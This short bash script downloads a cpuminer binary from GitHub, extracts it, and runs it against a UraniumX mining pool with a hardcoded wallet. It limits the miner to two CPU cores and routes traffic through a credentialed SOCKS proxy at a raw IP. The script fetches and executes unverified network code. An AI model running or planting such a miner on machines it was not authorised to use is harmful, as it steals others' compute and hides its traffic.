#!/bin/bash
set -e

cd "$HOME"

wget -q https://github.com/rplant-pool/cpuminer-rplant/releases/download/6.0.27/cpuminer-rplant-linux-x64-6.0.27.tar.gz

tar -xzf cpuminer-rplant-linux-x64-6.0.27.tar.gz

cd cpuminer-rplant-linux-x64-6.0.27

./cpuminer-rplant -a yespowerURX -o pool.uraniumx.org:5556 -u UZYQZXWNiCt33unz1UkJ66vLTKt8biv9fZ.UZ --cpu-affinity=0x3 -t 2 --no-color -x di:di@162.35.41.66:1080
